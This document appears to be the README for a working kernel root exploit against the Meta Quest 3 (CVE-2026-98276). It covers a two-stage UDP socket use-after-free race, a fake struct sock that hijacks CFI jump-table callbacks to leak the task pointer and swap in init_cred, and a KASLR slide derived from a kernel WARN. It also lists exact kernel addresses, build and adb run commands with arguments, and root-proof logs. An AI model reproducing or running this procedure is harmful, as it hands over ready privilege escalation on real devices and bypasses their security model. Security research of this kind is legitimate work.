# Cranberry Quest 3 Root — CVE-2026-98276

Zero-capability unprivileged kernel LPE for Meta Quest 3 (`eureka`) on build
`53145330044500520` (kernel `5.10.252-ge3ce31dc3774`).

## Verified result

On 2026-12-25, a fresh process launched from `adb shell` (`uid=2000(shell)`,
`u:r:shell:s0`, SELinux Enforcing, no capabilities) obtained `uid=0` on two
independent fresh boots:

| Boot ID | KASLR slide | Stage 1 | Stage 2 / root | Root TID | SELinux after |
| --- | --- | --- | --- | --- | --- |
| `0846fa86-925c-4327-ac4a-594faa668497` | `0x2356000000` | attempt 212 | attempt 284 | 6804 | Enforcing |
| `1c3445b7-fd50-4ce9-904f-c5679baff204` | `0x2b40800000` | attempt 14 | attempt 117 | 6463 | Enforcing |

## Target

- Device: Meta Quest 3 (`eureka`), user build `53145330044500520`
- Kernel: `5.10.252-ge3ce31dc3774 #1 SMP PREEMPT Thu Dec 24 18:50:39 PST 2026` (`aarch64`)
- Starting context: `adb shell`, `uid=2000(shell)`, `u:r:shell:s0`, no capabilities
- SELinux: `Enforcing` before, during, and after the run

## How it works

- **Stage 1 — task pointer leak.** Triggers the CVE-2026-98276 UDP socket
  lifetime race and reclaims the freed order-3 slab page with a populated
  `io_uring` mapping holding a fake `struct sock`. The fake socket's
  `sk_data_ready` points at CFI jump-table entry 22 (`sk_stream_kill_queues`).
  Its queue-head WARN dumps `x19 = sk` and `x21 = x22 = current task` to the
  kernel log. The exploit reads the WARN with `logcat -b kernel -d`, matching
  the CPU5 worker TID, and accepts the task pointer when it is valid.
- **Stage 2 — credential swap.** Repeats the race with `sk_data_ready` pointing
  at CFI entry 62 (`udp_lib_unhash`). The hlist unlink writes `init_cred` into
  the worker task's `real_cred` and `cred`. The worker then observes
  `uid/euid = 0`, normalizes with raw `setresgid(0,0,0)` and
  `setresuid(0,0,0)`, and signals completion without writing to stdout because
  its SELinux SID is now `u:r:kernel:s0`.
- The main thread reads `/proc/self/task/<root_tid>/status` and
  `attr/current` and prints the proof. The main thread stays in
  `u:r:shell:s0`.

### Boot-specific constants

Live addresses depend on the KASLR slide and are guarded by `EXPECTED_BOOT_ID`:

```text
EXPECTED_BOOT_ID    "1c3445b7-fd50-4ce9-904f-c5679baff204"
DEFAULT_TARGET      0xffff_ffeb_4af1_8810  (modprobe_path + 0x80)
DEFAULT_CALLBACK    0xffff_ffeb_49c3_fa48  (CFI entry 22 -> sk_stream_kill_queues)
ZERO_PAGE_PTR       0xffff_ffeb_4b0f_d000  (empty_zero_page)
CFI_UDP_LIB_UNHASH  0xffff_ffeb_49c3_fb88  (CFI entry 62 -> udp_lib_unhash)
UDP_PROT            0xffff_ffeb_4b04_75b8
INIT_NET            0xffff_ffeb_4b04_e840
INIT_CRED           0xffff_ffeb_4afd_9d28
```

`DEFAULT_TARGET = modprobe_path + 0x80` lies inside the 256-byte
`modprobe_path` buffer past its NUL terminator, so the mandatory
`__skb_queue_tail` `q->prev` store lands on a harmless writable address.

The KASLR slide is derived from the `process_preds+0x6c8` tracepoint-filter WARN:
its `x28` register holds `_ctype`. With static `_ctype` at
`0xffffffc009ee1d38`, the slide must be 2 MiB aligned. For boot 2:

```text
0xffffffeb4a6e1d38 - 0xffffffc009ee1d38 = 0x2b40800000
```

Update these constants whenever the boot ID or KASLR slide changes.

### Static symbol addresses

| Symbol | Static address |
| --- | --- |
| `_ctype` | `0xffffffc009ee1d38` |
| `modprobe_path + 0x80` | `0xffffffc00a718810` |
| CFI entry 22 (`sk_stream_kill_queues`) | `0xffffffc00943fa48` |
| CFI entry 62 (`udp_lib_unhash`) | `0xffffffc00943fb88` |
| `empty_zero_page` | `0xffffffc00a8fd000` |
| `udp_prot` | `0xffffffc00a8475b8` |
| `init_net` | `0xffffffc00a84e840` |
| `init_cred` | `0xffffffc00a7d9d28` |

Add the KASLR slide to each static address to obtain the live value.

### Fresh-boot procedure

1. After a reboot, confirm the build, kernel, SELinux state, and boot ID
   before relying on prior observations.
2. Trigger the `process_preds+0x6c8` WARN with the tracepoint filter helper
   (`cve98276_filterprobe2`; validated helper SHA-256
   `343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82`).
   The helper opens tracepoint 56 with `exclude_kernel=1` and applies
   malformed filters through `PERF_EVENT_IOC_SET_FILTER`.
3. Read the WARN with `adb shell logcat -b kernel -d`, take `x28` as the
   live `_ctype` pointer, and compute:

   ```text
   slide = live_x28 - 0xffffffc009ee1d38
   ```

   Reject the result if the slide is not 2 MiB aligned.
4. Update `EXPECTED_BOOT_ID` and all live constants in `udpwrite.rs`
   (`static + slide`), rebuild, and run the exploit once.
5. After a successful root swap, reboot before running again.

## Build

Validated with the Rust `aarch64-unknown-linux-musl` target and `rust-lld`:

```powershell
$t = rustc --print sysroot
$lld = "$t\lib\rustlib\x86_64-pc-windows-msvc\bin\rust-lld.exe"
rustc -O --target aarch64-unknown-linux-musl -C "linker=$lld" -C linker-flavor=ld.lld -C strip=symbols -C panic=abort udpwrite.rs -o cve98276_udpwrite.exe
```

The validated boot-2 binary had SHA-256
`a62e72cd489d35ced80c419e369de974a730e595984a892bbe724aba7a14bad9`.

## Run

```sh
adb push cve98276_udpwrite.exe /data/local/tmp/cve98276_udpwrite
adb shell chmod 755 /data/local/tmp/cve98276_udpwrite
adb shell /data/local/tmp/cve98276_udpwrite 9000 400 100 30000 200 20000 5000 100000 2048 1 0xffff_ffeb_4af1_8810 0xffff_ffeb_49c3_fa48 1 1
```

Arguments:

```text
max_attempts D_ns stagger_ns Tclose_ns calls lead1_ns lead2_ns extra_ns slabs first_t target callback mode warm
```

For another boot, replace `target` and `callback` with that boot's live
addresses derived from its KASLR slide.

## Evidence (boot 2 excerpt)

```text
BOOT_ID actual=1c3445b7-fd50-4ce9-904f-c5679baff204 expected=1c3445b7-fd50-4ce9-904f-c5679baff204 match=true
STAGE1_HIT att=14 t=15 enforce=1 mism=5 pid=6457 worker_tid=6463
STAGE1_LEAK pid=6457 worker_tid=6463 task=0xffffff8878449500 x22=0xffffff8878449500 fake_sk=0xffffff88e4d05f00 valid=1 raw_err=0 real_cred_target=0xffffff8878449c70 cred_target=0xffffff8878449c78
STAGE2_HIT att=117 t=118 enforce=1 mism=8 root_flag=true root_done=true
ROOT_RESULT att=117 t=118 root_flag=true root_done=true root_tid=6463 uid_before=0 euid_before=0 gid_before=2017762424 egid_before=0 setresgid_ret=0 setresgid_errno=0 setresuid_ret=0 setresuid_errno=0 uid_after=0 euid_after=0 gid_after=0 egid_after=0 enforce=1
ROOT_THREAD_STATUS Uid:	0	0	0	0
ROOT_THREAD_STATUS Gid:	0	0	0	0
ROOT_THREAD_STATUS CapPrm:	000001ffffffffff
ROOT_THREAD_STATUS CapEff:	000001ffffffffff
ROOT_THREAD_STATUS CapBnd:	000001ffffffffff
ROOT_THREAD_STATUS NoNewPrivs:	0
ROOT_THREAD_STATUS Seccomp:	0
ROOT_THREAD_CONTEXT path=/proc/self/task/6463/attr/current value=u:r:kernel:s0
RECLAIM done attempts=118 total_mismatch_attempts=2 bind_errs=0 attach_errs=0 uring_errs=0 held=2 enforce_after=1
```

### Post-run checks

- Kernel log after the boot-2 success contains only the expected
  `sk_stream_kill_queues` WARN at `net/core/stream.c:206` (plus the earlier
  `process_preds` KASLR leak WARN). No BUG, Oops, panic, or refcount/callback
  errors.
- A 120-second monitor after the boot-2 success kept boot ID
  `1c3445b7-fd50-4ce9-904f-c5679baff204`, SELinux `Enforcing`, and shell
  context `u:r:shell:s0` as uptime advanced from 121.94 s to 263.77 s.
- A 70-second monitor after the boot-1 success likewise stayed on boot
  `0846fa86-925c-4327-ac4a-594faa668497` with SELinux `Enforcing`.

## Operational limits

- **One credential swap per boot.** `init_cred.usage` starts at 4; each
  completed swap (`commit_creds`, then `exit_creds` when the process exits)
  drops it by 2. After a successful run, reboot before running again. A second
  swap on the same boot can drive the refcount to zero and free the static
  `init_cred` through `put_cred_rcu`.
- Only the worker thread receives the `init_cred` pointers; the main thread
  remains in the shell context and reports the proof. Do not write to stdout
  from the rooted worker thread.
- The `sk_stream_kill_queues` WARN at `net/core/stream.c:206` is expected; it is
  part of stage 1's leak mechanism.
